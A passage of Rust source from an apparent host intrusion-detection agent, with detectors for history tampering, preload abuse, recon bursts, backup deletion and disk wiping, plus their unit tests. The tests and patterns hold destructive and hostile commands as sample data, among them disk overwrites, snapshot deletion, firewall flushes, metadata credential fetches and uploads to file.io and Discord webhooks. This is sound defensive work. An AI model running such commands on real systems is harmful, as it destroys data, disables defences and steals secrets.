        // second look without shell quoting tricks that do not change the command: `\history -c`, `h""istory -c`, `h''istory -c`
        let plain = cmd.replace('\\', "").replace("\"\"", "").replace("''", "");
        if plain != cmd { history_tamper_plain(&plain) } else { None }
    })
}

fn history_tamper_plain(cmd: &str) -> Option<&'static str> {
    static OFF: OnceLock<Regex> = OnceLock::new();
    static WIPE: OnceLock<Regex> = OnceLock::new();
    static TRUNC: OnceLock<Regex> = OnceLock::new();
    // 0.9.19 (real case 16.12.): a check that only searches the history for these words (`grep -E "history -c|..."`,
    // `echo "... history -c ..."`) is no tampering - the pattern is text there, not a command
    let text_free = without_quoted_text(cmd);
    let c = text_free.trim();
    if re(&OFF, r#"(^|[\s;&|(`'"])(unset\s+(-v\s+)?HISTFILE\b|(export\s+)?HISTFILE=['"]?/dev/null|(export\s+)?HIST(FILE)?SIZE=['"]?0['"]?(\s|;|$)|set\s+\+o\s+history\b|(export\s+)?HISTIGNORE=['"]?\*['"]?(\s|;|$))"#)
        .is_match(c)
    {
        return Some("command history switched off");
    }
    // 0.9.19: a quote also starts a word (`echo "history -c" | sh`): text that is handed to a shell is recognised
    if re(&WIPE, r#"(^|[\s;&|(`'"])history\s+-[a-z]*c"#).is_match(c) {
        return Some("command history cleared");
    }
    // `> file` (not `>>`) into a history file, a link to /dev/null, shred/truncate/wipe of it
    if re(&TRUNC, r#"(^|[^>0-9&])>\s*['"]?(\$\{?HISTFILE\}?|\S*/\.(bash|zsh|sh|ash)_history|~/\.history)['"]?(\s|;|&|\||\)|$)|\bln\s+-\S*s\S*\s+/dev/null\s+\S*(_history|\$\{?HISTFILE\}?)|\b(shred|truncate|wipe|srm)\s.*(_history|\$\{?HISTFILE\}?)"#)
        .is_match(c)
    {
        return Some("command history file wiped");
    }
    None
}

/// 0.9.8: `systemd-run` with a timer (`--on-calendar`, `--on-active`, `--on-boot` …): a transient timer runs a command
/// later or repeatedly without any unit file on disk (it lives in /run and is gone after a reboot – a quiet way to
/// schedule a payload). Returns (severity, part of the command line from systemd-run on). A shell one-liner, a program
/// in a temporary folder or a network/decoding tool as payload → high. Podman health checks (which use exactly such
/// timers) are exempt.
pub fn systemd_run_timer(cmd: &str, chain: &[String]) -> Option<(&'static str, String)> {
    static RUN: OnceLock<Regex> = OnceLock::new();
    static TIMER: OnceLock<Regex> = OnceLock::new();
    static PAY: OnceLock<Regex> = OnceLock::new();
    let m = re(&RUN, r"(^|[\s;&|(`/])systemd-run\s").find(cmd)?;
    let part = cmd[m.start()..].trim_start_matches([' ', ';', '&', '|', '(', '`', '/']).to_string();
    if !re(&TIMER, r"\s--on-(calendar|active|boot|startup|unit-active|unit-inactive|clock-change|timezone-change)\b").is_match(&part) {
        return None;
    }
    if part.contains("podman") && part.contains("healthcheck") || chain.iter().skip(1).any(|c| c == "podman" || c == "conmon") {
        return None;
    }
    let pay = re(&PAY, r"(?i)\s(\S*/)?(sh|bash|dash|zsh|ksh)\s+-\S*c\b|/tmp/|/var/tmp/|/dev/shm/|\b(curl|wget|nc|ncat|socat)\s|/dev/tcp/|\bbase64\b|\b(python[0-9.]*|perl|ruby|php[0-9.]*)\s+(-\S+\s+)*-[ce]\s")
        .is_match(&part);
    Some((if pay { "high" } else { "medium" }, part))
}

/// 0.9.8: a library preloaded into a program (`LD_PRELOAD`/`LD_AUDIT` entry) that lies where libraries never belong:
/// temporary folders, home and web folders, hidden folders, relative paths – or an existing file that is not
/// root-owned or writable by others (`trust::safe_path_entry`). Bare names (`libjemalloc.so.2`, fakeroot) are
/// resolved by the loader from the system library paths and do not count; a path that does not exist on the host
/// (a container's own file system) is not judged.
pub fn suspicious_preload(entry: &str) -> bool {
    let e = entry.trim_matches(['\'', '"']);
    if e.is_empty() || !e.contains('/') {
        return false;
    }
    if !e.starts_with('/') {
        return true;
    }
    const ODD: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/", "/run/user/", "/home/", "/root/", "/var/www/", "/srv/", "/var/lib/php/", "/proc/"];
    if ODD.iter().any(|d| e.starts_with(d)) || e.contains("/.") {
        return true;
    }
    if e.contains('$') {
        return false; // $LIB / $PLATFORM tokens – resolved by the loader inside system folders
    }
    if std::fs::symlink_metadata(e).is_err() {
        return false;
    }
    // system folders: the library itself must be root-owned and not writable by others (some distributions keep
    // /usr/local group-writable for the staff group – the full folder chain would make every self-built jemalloc odd)
    const SYSTEM: &[&str] = &["/usr/", "/lib/", "/lib64/", "/lib32/", "/libx32/", "/opt/", "/snap/", "/nix/store/"];
    if SYSTEM.iter().any(|d| e.starts_with(d)) {
        use std::os::unix::fs::MetadataExt;
        return !std::fs::metadata(e).is_ok_and(|m| m.uid() == 0 && m.mode() & 0o022 == 0);
    }
    !tyrosd_core::trust::safe_path_entry(e)
}

/// Suspicious `LD_PRELOAD`/`LD_AUDIT` entry in `NAME=value` assignments (a command line, or the values the agent took
/// from a starting program's environment, written as `NAME='value'`): (variable, entry). Unquoted values end at the
/// next blank; inside a value, entries are separated by `:` or blanks (as the loader does).
pub fn preload_findings(text: &str) -> Option<(String, String)> {
    static R: OnceLock<Regex> = OnceLock::new();
    for c in re(&R, r#"\b(LD_PRELOAD|LD_AUDIT)=(?:'([^']*)'|"([^"]*)"|([^\s;|&)]*))"#).captures_iter(text) {
        let var = c[1].to_string();
        let val = c.get(2).or(c.get(3)).or(c.get(4)).map(|m| m.as_str()).unwrap_or("");
        for e in val.split([':', ' ']) {
            if suspicious_preload(e) {
                return Some((var, e.to_string()));
            }
        }
    }
    None
}

/// Discovery command → a stable verb (`ps`, `read:/etc/passwd`, `ip-addr` …), None for everything else
pub fn recon_verb(cmd: &str) -> Option<String> {
    let mut it = cmd.split_whitespace();
    let prog = base(it.next()?);
    let args: Vec<&str> = it.collect();
    let has = |a: &str| args.iter().any(|x| *x == a || x.starts_with(a));
    const PLAIN: &[&str] = &["id", "whoami", "uname", "hostname", "hostnamectl", "w", "who", "last", "lastlog", "groups", "getent", "ifconfig", "netstat", "ss",
        "arp", "route", "lsmod", "dmidecode", "lscpu", "lsblk", "printenv", "env", "pgrep", "timedatectl", "locale", "lspci", "lsusb", "nproc", "users",
        "showmount", "smbclient", "nmcli", "resolvectl", "getcap", "virt-what", "systemd-detect-virt", "lshw", "hwinfo", "ps", "localectl", "lsb_release"];
    if PLAIN.contains(&prog) {
        // bare `env`/`printenv` with a command after them is a launcher, not discovery
        if matches!(prog, "env" | "printenv") && !args.is_empty() && !args[0].starts_with('-') {
            return None;
        }
        return Some(prog.to_string());
    }
    match prog {
        // `ip` accepts any unique prefix of its objects (`ip neighbour`, `ip neighbor`, `ip n`): one verb per object
        "ip" => {
            let obj = args.iter().find(|a| !a.starts_with('-'))?;
            let canon = [("address", 1), ("route", 1), ("neighbour", 1), ("neighbor", 1), ("link", 1)]
                .iter()
                .find(|(full, min)| obj.len() >= *min && full.starts_with(*obj))
                .map(|(full, _)| if *full == "neighbor" { "neighbour" } else { full })?;
            Some(format!("ip-{canon}"))
        }
        "ls" if args.iter().any(|a| *a == "/etc/init.d" || *a == "/etc/init.d/" || (a.starts_with("/etc/rc") && a.contains(".d"))) => Some("ls-init".into()),
        "find" if args.first().is_some_and(|a| a.starts_with("/lib/modules") || a.starts_with("/usr/lib/modules")) && args.iter().any(|a| a.contains(".ko")) => {
            Some("find-modules".into())
        }
        "systemctl" if has("list-") || has("--type") || has("--all") || has("status") && args.len() == 1 => Some("systemctl-list".into()),
        "service" if has("--status-all") => Some("service-list".into()),
        "crontab" if has("-l") => Some("crontab-l".into()),
        "sudo" if has("-l") && args.len() <= 2 => Some("sudo-l".into()),
        "lsof" if has("-i") => Some("lsof-i".into()),
        "find" if has("-perm") || has("-writable") || has("-user") || has("-uid") || has("-nouser") => Some("find-perm".into()),
        "cat" | "head" | "tail" | "less" | "more" | "grep" => {
            const FILES: &[&str] = &["/etc/passwd", "/etc/group", "/etc/shadow", "/etc/sudoers", "/etc/os-release", "/etc/lsb-release", "/etc/issue",
                "/etc/resolv.conf", "/etc/hosts", "/proc/version", "/proc/cpuinfo", "/proc/mounts", "/etc/fstab", "/etc/exports", "/etc/login.defs",
                "/etc/security/pwquality.conf", "/etc/pam.d/common-password", "/proc/net/tcp", "/proc/net/arp", "/etc/crontab", "/etc/mtab", "/proc/scsi/scsi"];
            if let Some(f) = args.iter().find(|a| FILES.contains(a)) {
                return Some(format!("read:{f}"));
            }
            // all DMI fields count as one verb (hardware/VM check), all other release files as one
            if args.iter().any(|a| a.starts_with("/sys/class/dmi/id/") || a.starts_with("/sys/devices/virtual/dmi/id/")) {
                return Some("read:dmi".into());
            }
            args.iter().any(|a| a.starts_with("/etc/") && a.ends_with("release") && !a[5..].contains('/')).then(|| "read:release".into())
        }
        _ => None,
    }
}

/// Discovery verbs that say something on their own when the web server account runs them (0.9.11, purple-team web set
/// 05.12.2026: `cat /etc/passwd`, `grep x:0: /etc/passwd`, `ip route` as www-data went unnoticed). A web application does
/// not start such programs; an intruder with a shell as the web user does.
pub fn strong_recon(verb: &str) -> bool {
    matches!(
        verb,
        "id" | "whoami" | "getent" | "groups" | "ifconfig" | "netstat" | "ss" | "arp" | "route" | "ip-address" | "ip-route" | "ip-neighbour"
            | "read:/etc/passwd" | "read:/etc/shadow" | "read:/etc/group" | "read:/etc/sudoers" | "read:/proc/net/tcp" | "read:/proc/net/arp"
            | "sudo-l" | "find-perm" | "getcap" | "crontab-l" | "lsof-i"
    )
}

/// Wiping or encrypting files with tools a web application never starts (0.9.11): secure delete (`shred`), file
/// encryption (`ccrypt`, `openssl enc`, `gpg --symmetric`, password-protected zip/7z) – covering tracks or ransomware
/// done by hand. Only checked for the web server account.
pub fn wipe_or_encrypt(cmd: &str) -> Option<&'static str> {
    let mut it = cmd.split_whitespace();
    let prog = base(it.next()?);
    let args: Vec<&str> = it.collect();
    let has = |a: &str| args.iter().any(|x| *x == a);
    match prog {
        "shred" | "srm" | "wipe" => Some("files securely deleted (shred/srm/wipe)"),
        "ccrypt" | "ccencrypt" | "ccat" | "cccrypt" => Some("files encrypted (ccrypt)"),
        "openssl" if args.first().is_some_and(|a| *a == "enc" || a.starts_with("aes") || a.starts_with("des") || a.starts_with("chacha")) => {
            Some("files encrypted (openssl enc)")
        }
        "gpg" | "gpg2" if has("-c") || has("--symmetric") => Some("files encrypted (gpg --symmetric)"),
        "zip" if has("-e") || has("--encrypt") || has("-P") || has("--password") => Some("password-protected archive (zip)"),
        "7z" | "7za" | "7zz" if args.iter().any(|a| a.starts_with("-p")) => Some("password-protected archive (7z)"),
        _ => None,
    }
}

/// Weight of a discovery verb (0.9.8): checking for a VM/sandbox and looking for ways to become root say more about
/// intent than listing users or addresses – they count twice. The threshold stays the same.
pub fn recon_weight(verb: &str) -> usize {
    match verb {
        "dmidecode" | "virt-what" | "systemd-detect-virt" | "read:dmi" | "read:/proc/scsi/scsi" | "sudo-l" | "find-perm" | "getcap" | "read:/etc/sudoers" => 2,
        _ => 1,
    }
}

/// 0.9.22 (F1): system information every package script, installer or AI tool asks for (OS, kernel, hardware, time zone)
pub fn recon_harmless(verb: &str) -> bool {
    matches!(verb, "uname" | "lsb_release" | "hostname" | "hostnamectl" | "lscpu" | "lsblk" | "nproc" | "timedatectl" | "locale" | "localectl" | "lspci" | "lsusb"
        | "lshw" | "hwinfo" | "read:/etc/os-release" | "read:/etc/lsb-release" | "read:release" | "read:/etc/issue" | "read:/proc/version" | "read:/proc/cpuinfo")
}

/// Burst of discovery commands per session (the same verb counts once)
pub struct Recon {
    window: Duration,
    seen: HashMap<i64, Vec<(Instant, String)>>,
}

impl Recon {
    pub fn new(window: Duration) -> Self {
        Recon { window, seen: HashMap::new() }
    }

    /// Web context (0.9.22, F1): harmless system verbs (`uname`, `lsb_release`, ...) alone never count - a report needs at least
    /// one attack verb (`id`, `whoami`, passwd/shadow, network listing, `find -perm` ...) plus one more distinct verb.
    pub fn note_web(&mut self, session: i64, verb: String, now: Instant) -> Option<Vec<String>> {
        let w = self.window;
        self.seen.retain(|_, v| {
            v.retain(|(t, _)| now.duration_since(*t) < w);
            !v.is_empty()
        });
        let v = self.seen.entry(session).or_default();
        if !v.iter().any(|(_, x)| *x == verb) {
            v.push((now, verb));
        }
        let attack = v.iter().filter(|(_, x)| !recon_harmless(x)).count();
        if attack >= 1 && v.len() >= 2 {
            let out = v.iter().map(|(_, x)| x.clone()).collect();
            v.clear();
            return Some(out);
        }
        None
    }

    /// Records a verb for a session; returns the distinct verbs once their weight (`recon_weight`) reaches the threshold
    pub fn note(&mut self, session: i64, verb: String, threshold: usize, weighted: bool, now: Instant) -> Option<Vec<String>> {
        let w = self.window;
        self.seen.retain(|_, v| {
            v.retain(|(t, _)| now.duration_since(*t) < w);
            !v.is_empty()
        });
        let v = self.seen.entry(session).or_default();
        if !v.iter().any(|(_, x)| *x == verb) {
            v.push((now, verb));
        }
        if v.iter().map(|(_, x)| if weighted { recon_weight(x) } else { 1 }).sum::<usize>() >= threshold {
            let out = v.iter().map(|(_, x)| x.clone()).collect();
            v.clear(); // report once per burst
            return Some(out);
        }
        None
    }
}

/// Session id of a process (falls back to the parent while the process is already gone)
pub fn session(pid: u32, ppid: u32) -> i64 {
    // SAFETY: getsid only reads kernel state for the given pid
    let s = unsafe { libc::getsid(pid as libc::pid_t) };
    if s > 0 {
        return s as i64;
    }
    let s = unsafe { libc::getsid(ppid as libc::pid_t) };
    if s > 0 {
        s as i64
    } else {
        -(ppid as i64)
    }
}

/// Programs whose discovery commands are routine (login banner, monitoring, configuration management).
/// 0.9.15 (RB-1): `chain` must come from `proc::trusted_chain` – a parent counts only if its program (or script) is a
/// system program of that name, so a renamed tool (`ln -s /bin/bash /tmp/check_x`) gets no exception.
pub fn routine_recon(chain: &[String]) -> bool {
    const ROUTINE: &[&str] = &["50-landscape-sy", "landscape-sysin", "update-motd", "run-parts", "zabbix_agentd", "zabbix_agent2", "telegraf", "node_exporter",
        "netdata", "nagios", "nrpe", "check_mk_agent", "datadog-agent", "newrelic-infra", "facter", "puppet", "salt-minion", "chef-client", "collectd",
        "munin-node", "icinga2", "sosreport", "needrestart", "unattended-upgr", "apt-check", "landscape-clien", "cloud-init", "tyrosecd", "plesk", "sw-engine",
        "cpanel", "whmapi1", "imunify-agent", "lfd", "csf"];
    chain.iter().skip(1).any(|c| ROUTINE.contains(&c.as_str()) || c.starts_with("check_"))
}

static RECON: OnceLock<Mutex<Recon>> = OnceLock::new();

/// Notes a discovery command; returns the verbs once a burst is reached (web context: 2, otherwise 6 in 2 min)
/// `trusted_chain`: names for exceptions (`proc::trusted_chain`), only computed once a discovery verb matched
pub fn recon_burst(p: &Info, trusted_chain: impl FnOnce() -> Vec<String>, web: bool) -> Option<Vec<String>> {
    let verb = recon_verb(&p.cmdline).or_else(|| recon_verb(&format!("{} {}", p.comm, p.cmdline.split_once(' ').map(|x| x.1).unwrap_or(""))))?;
    if routine_recon(&trusted_chain()) {
        return None;
    }
    let sid = session(p.pid, p.ppid);
    let r = RECON.get_or_init(|| Mutex::new(Recon::new(Duration::from_secs(120))));
    let mut g = r.lock().ok()?;
    if web {
        g.note_web(-1_000_000 - sid, verb, Instant::now())
    } else {
        g.note(sid, verb, 6, true, Instant::now())
    }
}

/// V4-06 (0.9.15, T1490): a backup tool deletes snapshots or a whole repository – `restic forget`, `borg delete`,
/// `duplicity remove-*`, `rdiff-backup --remove-older-than`, `zfs destroy pool@snap`, `btrfs subvolume delete`,
/// `snapper delete`, `timeshift --delete[-all]`, `proxmox-backup-client forget|prune`. Rotation runs these from a
/// scheduled job (`scheduled_job`, decided by the caller); by hand or from a web server they are reported.
pub fn backup_tool_delete(cmd: &str) -> Option<&'static str> {
    static R: OnceLock<Regex> = OnceLock::new();
    let c = cmd.to_ascii_lowercase();
    let m = re(&R, r"(?:^|[\s;&|(/])(?:restic\s(?:[^;&|]*\s)?forget\b|borg\s(?:[^;&|]*\s)?delete\b|duplicity\s(?:[^;&|]*\s)?remove-(?:all-but-n-full|all-inc-of-but-n-full|older-than)\b|rdiff-backup\s(?:[^;&|]*\s)?(?:--remove-older-than|remove\s+increments)\b|zfs\s+destroy\s[^;&|]*@|btrfs\s+(?:subvolume|sub|subvol)\s+(?:delete|del)\b|snapper\s(?:[^;&|]*\s)?(?:delete|rm|remove)\b|timeshift\s(?:[^;&|]*\s)?--delete(?:-all)?\b|proxmox-backup-client\s(?:[^;&|]*\s)?(?:forget|prune)\b)")
        .find(&c)?;
    let w = m.as_str();
    Some(if ["zfs", "btrfs", "snapper", "timeshift"].iter().any(|t| w.contains(t)) { "snapshots deleted" } else { "backups deleted with the backup tool" })
}

/// V4-06 (0.9.15, T1561): a block device in use (mounted, swap, or holding LVM/RAID/crypt) is overwritten or formatted:
/// `dd of=/dev/…`, `shred /dev/…`, `wipefs -a`, `blkdiscard`, `mkfs*`, `sgdisk --zap-all`. Returns (what, device). A
/// new, unused disk being prepared is not reported (`in_use` = `device_in_use`).
pub fn disk_wipe(cmd: &str, in_use: &dyn Fn(&str) -> bool) -> Option<(&'static str, String)> {
    static R: OnceLock<Regex> = OnceLock::new();
    let r = re(&R, r"(?:^|[\s;&|(/])(dd\s[^;&|]*\bof=|shred\s[^;&|]*?|wipefs\s[^;&|]*(?:-a\b|--all\b)[^;&|]*?|blkdiscard\s[^;&|]*?|mkfs(?:\.[a-z0-9]+)?\s[^;&|]*?|mke2fs\s[^;&|]*?|sgdisk\s[^;&|]*(?:-Z\b|--zap-all\b)[^;&|]*?)\s*(/dev/(?:[shv]d[a-z]+\d*|xvd[a-z]+\d*|nvme\d+n\d+(?:p\d+)?|mmcblk\d+(?:p\d+)?|md\d+(?:p\d+)?|dm-\d+|mapper/[\w.-]+|disk/by-[a-z]+/[\w.:-]+))\b");
    for c in r.captures_iter(cmd) {
        let tool = c.get(1).map(|m| m.as_str().trim_start()).unwrap_or("");
        let Some(dev) = c.get(2).map(|m| m.as_str()) else { continue };
        if in_use(dev) {
            let what = if tool.starts_with("dd") || tool.starts_with("shred") { "disk in use overwritten" } else { "disk in use wiped or formatted" };
            return Some((what, dev.to_string()));
        }
    }
    None
}

/// Kernel name of a block device (`/dev/mapper/vg-root` → `dm-0`, `/dev/sda1` → `sda1`)
fn block_name(dev: &str) -> Option<String> {
    let real = std::fs::canonicalize(dev).ok()?;
    real.to_string_lossy().strip_prefix("/dev/").filter(|n| !n.contains('/')).map(str::to_string)
}

/// Is the block device in use: itself or one of its partitions mounted, used as swap, or held by LVM/RAID/dm-crypt
/// (`/sys/class/block/<name>/holders`)
pub fn device_in_use(dev: &str) -> bool {
    let Some(name) = block_name(dev) else { return false };
    let mut names = vec![name.clone()];
    if let Ok(rd) = std::fs::read_dir(format!("/sys/class/block/{name}")) {
        names.extend(rd.flatten().filter_map(|e| e.file_name().to_str().map(str::to_string)).filter(|n| n.starts_with(&name) && n != &name));
    }
    let held = |n: &str| std::fs::read_dir(format!("/sys/class/block/{n}/holders")).is_ok_and(|mut d| d.next().is_some());
    let sources: Vec<String> = ["/proc/mounts", "/proc/swaps"]
        .iter()
        .filter_map(|f| std::fs::read_to_string(f).ok())
        .flat_map(|t| t.lines().filter_map(|l| l.split_whitespace().next().map(str::to_string)).collect::<Vec<_>>())
        .filter(|s| s.starts_with("/dev/"))
        .filter_map(|s| block_name(&s))
        .collect();
    names.iter().any(|n| held(n) || sources.contains(n))
}

/// Unit of a systemd service from `/proc/<pid>/cgroup` (`0::/system.slice/restic-backup.service` → `restic-backup.service`)
pub fn cgroup_service(cgroup: &str) -> Option<String> {
    cgroup.lines().filter_map(|l| l.splitn(3, ':').nth(2)).flat_map(|p| p.split('/')).filter(|c| c.ends_with(".service")).next_back().map(str::to_string)
}

/// The service has a timer unit on disk (not a transient one from `systemd-run`: those live in /run)
pub fn timer_for(service: &str, exists: &dyn Fn(&str) -> bool) -> bool {
    let Some(stem) = service.strip_suffix(".service") else { return false };
    let mut names = vec![format!("{stem}.timer")];
    if let Some((tmpl, _)) = stem.split_once('@') {
        names.push(format!("{tmpl}@.timer"));
    }
    ["/etc/systemd/system/", "/usr/lib/systemd/system/", "/lib/systemd/system/", "/usr/local/lib/systemd/system/"]
        .iter()
        .any(|d| names.iter().any(|n| exists(&format!("{d}{n}"))))
}

/// V4-06 (0.9.15): the process runs as a scheduled job – a parent is cron/crond/anacron/run-parts/atd by its program file
/// (`trusted_chain` from `proc::trusted_chain`), or the process (or its nearest running parent) belongs to a systemd
/// service that has a timer. Backup rotation runs this way; an admin or an intruder at a shell does not.
pub fn scheduled_job(pid: u32, trusted_chain: &[String]) -> bool {
    if trusted_chain.iter().skip(1).any(|c| matches!(c.as_str(), "cron" | "crond" | "anacron" | "run-parts" | "atd" | "fcron")) {
        return true;
    }
    let mut cur = pid as i32;
    for _ in 0..8 {
        if let Ok(cg) = std::fs::read_to_string(format!("/proc/{cur}/cgroup")) {
            return cgroup_service(&cg).is_some_and(|s| timer_for(&s, &|p| std::path::Path::new(p).is_file()));
        }
        match tyrosd_core::proctable::get(cur, None) {
            Some(e) if e.ppid > 1 => cur = e.ppid,
            _ => return false,
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    /// V4-06 (0.9.15): backup tools deleting snapshots/repositories, disks in use overwritten
    #[test]
    fn backup_and_disk_destruction() {
        for c in ["restic -r /srv/restic forget --keep-last 0 --prune", "borg delete /mnt/borg/repo", "borg delete --force ssh://u@h/./repo",
            "duplicity remove-older-than 1D --force file:///backup", "rdiff-backup --remove-older-than 0B /backup/x", "zfs destroy -r tank/data@daily-2026",
            "btrfs subvolume delete /.snapshots/12/snapshot", "snapper -c root delete 1-50", "timeshift --delete-all --yes",
            "proxmox-backup-client forget host/web/2026-12-01T00:00:00Z", "/usr/bin/restic forget latest"] {
            assert!(backup_tool_delete(c).is_some(), "{c}");
        }
        for c in ["restic backup /srv", "restic snapshots", "borg create ::x /srv", "borg list /mnt/borg", "zfs destroy tank/scratch", "zfs snapshot tank@x",
            "btrfs subvolume list /", "snapper list", "timeshift --create", "grep forget notes.txt", "du -sh /tmp/borg-cache"] {
            assert!(backup_tool_delete(c).is_none(), "{c}");
        }
        let used = |d: &str| matches!(d, "/dev/sda" | "/dev/sda1" | "/dev/nvme0n1" | "/dev/mapper/vg-root" | "/dev/md0");
        for c in ["dd if=/dev/zero of=/dev/sda bs=1M", "dd if=/dev/urandom of=/dev/nvme0n1 bs=4M status=progress", "shred -n 1 -z /dev/sda1",
            "wipefs -a /dev/sda", "wipefs --all --force /dev/md0", "mkfs.ext4 -F /dev/sda1", "blkdiscard -f /dev/nvme0n1", "sgdisk --zap-all /dev/sda",
            "mkfs.xfs -f /dev/mapper/vg-root", "/usr/bin/dd if=/dev/zero of=/dev/sda"] {
            assert!(disk_wipe(c, &used).is_some(), "{c}");
        }
        // new/unused disks, files, reading a disk, listing signatures
        for c in ["mkfs.ext4 /dev/sdb1", "dd if=/dev/zero of=/dev/sdb bs=1M", "dd if=/dev/sda of=/srv/img/sda.img", "dd if=/dev/zero of=/swapfile bs=1M count=1024",
            "wipefs /dev/sda", "shred -u /home/a/secret.txt", "mkfs.ext4 /root/disk.img", "dd if=/dev/zero of=/dev/null"] {
            assert!(disk_wipe(c, &used).is_none(), "{c}");
        }
    }

    #[test]
    fn scheduled_jobs() {
        assert_eq!(cgroup_service("0::/system.slice/restic-backup.service\n").as_deref(), Some("restic-backup.service"));
        assert_eq!(cgroup_service("12:pids:/user.slice\n1:name=systemd:/system.slice/borgmatic.service\n").as_deref(), Some("borgmatic.service"));
        assert_eq!(cgroup_service("0::/user.slice/user-0.slice/session-4.scope\n"), None);
        let files = |p: &str| {
            matches!(p, "/etc/systemd/system/restic-backup.timer" | "/lib/systemd/system/borgmatic.timer" | "/etc/systemd/system/backup@.timer")
        };
        assert!(timer_for("restic-backup.service", &files) && timer_for("borgmatic.service", &files) && timer_for("backup@db.service", &files));
        assert!(!timer_for("nginx.service", &files) && !timer_for("session-4.scope", &files));
        // cron by its program file (names from proc::trusted_chain): an unverified parent named cron does not count
        assert!(scheduled_job(u32::MAX - 7, &["rm".into(), "sh".into(), "cron".into()]));
        assert!(!scheduled_job(u32::MAX - 7, &["rm".into(), "bash".into(), "?cron".into()]));
        assert!(!scheduled_job(u32::MAX - 7, &["rm".into(), "bash".into(), "sshd".into()]));
    }

    fn info(comm: &str, exe: &str, cmdline: &str) -> Info {
        Info { pid: 999_999, ppid: 1, comm: comm.into(), exe: exe.into(), cmdline: cmdline.into(), gone: true }
    }

    #[test]
    fn scripts_from_tmp() {
        assert_eq!(tmp_script(&info("sh", "/usr/bin/dash", "sh /tmp/image.png"), None).as_deref(), Some("/tmp/image.png"));
        assert_eq!(tmp_script(&info("bash", "/usr/bin/bash", "bash -x /dev/shm/.a"), None).as_deref(), Some("/dev/shm/.a"));
        assert_eq!(tmp_script(&info("python3", "/usr/bin/python3.12", "python3 run.py"), Some("/var/tmp/x")).as_deref(), Some("/var/tmp/x/run.py"));
        assert!(tmp_script(&info("bash", "/usr/bin/bash", "bash -c /tmp/x"), None).is_none(), "inline code is checked elsewhere");
        assert!(tmp_script(&info("bash", "/usr/bin/bash", "bash /usr/local/bin/backup.sh"), None).is_none());
        assert!(tmp_script(&info("sh", "/usr/bin/dash", "sh /tmp/apt-dpkg-install-x/postinst"), None).is_none());
        assert!(tmp_script(&info("python3", "/usr/bin/python3", "python3 /tmp/.ansible-root/tmp/AnsiballZ_setup.py"), None).is_none());
        assert!(tmp_script(&info("curl", "/usr/bin/curl", "curl /tmp/x"), None).is_none(), "not an interpreter");
        assert!(tmp_script(&info("bash", "/usr/bin/bash", "bash run.sh"), Some("/root")).is_none());
    }

    #[test]
    fn impairments() {
        for c in ["auditctl -D", "auditctl -e 0", "systemctl stop auditd", "systemctl disable --now fail2ban.service", "systemctl mask systemd-journald",
            "service rsyslog stop", "ufw disable", "iptables -F", "iptables -F INPUT", "nft flush ruleset", "setenforce 0", "sysctl -w kernel.randomize_va_space=0"] {
            assert!(impairment(c).is_some(), "{c}");
        }
        for c in ["auditctl -l", "systemctl restart rsyslog", "systemctl status auditd", "ufw allow 22/tcp", "iptables -L", "systemctl stop nginx", "journalctl -u ssh", "journalctl --vacuum-time=7d",
            "iptables -F ufw-before-input", "iptables -w -F f2b-sshd", "iptables -t nat -F DOCKER"] {
            assert!(impairment(c).is_none(), "{c}");
        }
    }

    #[test]
    fn memory_and_credentials() {
        assert!(proc_mem("dd if=/proc/1234/mem of=/tmp/x bs=1 skip=1 count=2"));
        assert!(proc_mem("dd if=/proc/\"${PID}\"/mem of=/tmp/out"));
        assert!(!proc_mem("cat /proc/meminfo") && !proc_mem("cat /proc/1/maps"));
        assert_eq!(credential_hunt("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/").map(|x| x.0), Some("high"));
        assert_eq!(credential_hunt("find / -name id_rsa -type f").map(|x| x.0), Some("medium"));
        assert_eq!(credential_hunt("find / -name credentials -type f -path */.aws/*").map(|x| x.0), Some("medium"));
        assert!(credential_hunt("find /var/www -name '*.php' -mtime -1").is_none());
        assert!(credential_hunt("curl http://169.254.169.254/latest/meta-data/instance-id").is_none(), "instance id is harmless");
    }

    #[test]
    fn discovery_and_exfil() {
        assert!(security_discovery("ps aux | grep -E falcon|sentinel|wazuh"));
        assert!(security_discovery("pgrep -f auditd|osquery"));
        assert!(!security_discovery("systemctl status fail2ban"));
        assert!(!security_discovery("grep wazuh /etc/hosts"));
        assert_eq!(exfil("curl -F file=@/tmp/a.tgz https://file.io").map(|x| x.0), Some("exfil_upload"));
        assert_eq!(exfil("curl -H x -d @/tmp/d https://discord.com/api/webhooks/1/abc").map(|x| x.0), Some("exfil_upload"));
        assert_eq!(exfil("python3 -m http.server 9090").map(|x| x.0), Some("adhoc_webserver"));
        assert_eq!(exfil("php -S 0.0.0.0:8080").map(|x| x.0), Some("adhoc_webserver"));
        assert_eq!(exfil("find / -name places.sqlite").map(|x| x.0), Some("browser_data"));
        assert!(exfil("curl -fsSL https://get.tyrosec.com/install.sh").is_none());
        assert!(exfil("php artisan serve").is_none());
    }

    #[test]
    fn timestomp_archive_trap() {
        assert!(timestomp("touch -a -t 197001010000.00 /tmp/x").is_some());
        assert!(timestomp("touch -d @0 /var/www/html/index.php").is_some());
        assert!(timestomp("touch -r /bin/ls /tmp/.x").is_some());
        assert!(timestomp("touch -d '2 hours ago' /tmp/stamp").is_none() && timestomp("touch /tmp/x").is_none() && timestomp("touch -t 202512010000 x").is_none());
        assert!(sensitive_archive("tar czf /tmp/a.tgz /etc/passwd /etc/shadow"));
        assert!(sensitive_archive("python3 -c import gzip; gzip.open('/tmp/x.gz','wb').write(open('/root/.bash_history','rb').read())"));
        assert!(!sensitive_archive("tar czf /backup/www.tgz /var/www/html") && !sensitive_archive("gzip -9 access.log"));
        assert!(sensitive_archive("zip /tmp/x.zip /var/log/wtmp /var/log/btmp"));
        assert!(download_exec("python3 -c import requests;import os;s=requests.session();os.system('sh x.sh')"));
        assert!(download_exec("perl -e use LWP::Simple; getstore('http://x/y','/tmp/y'); system('/tmp/y')"));
        assert!(!download_exec("python3 -c import requests; print(requests.get('https://x').status_code)"), "download only");
        assert!(!download_exec("python3 manage.py migrate"));
        assert_eq!(credential_hunt("bash -c if [[ \"$(head -c 15 x | strings)\" == \"SQLite format 3\" ]]; then echo x; fi").map(|x| x.0), Some("medium"));
        assert!(trap_payload("bash -c trap 'nohup sh /tmp/x &' EXIT"));
        assert!(trap_payload("sh -c trap \"echo x >> /tmp/log\" DEBUG"));
        assert!(!trap_payload("bash -c trap 'rm -f $tmpfile' EXIT") && !trap_payload("trap cleanup EXIT"));
    }

    #[test]
    fn web_user_single_commands() {
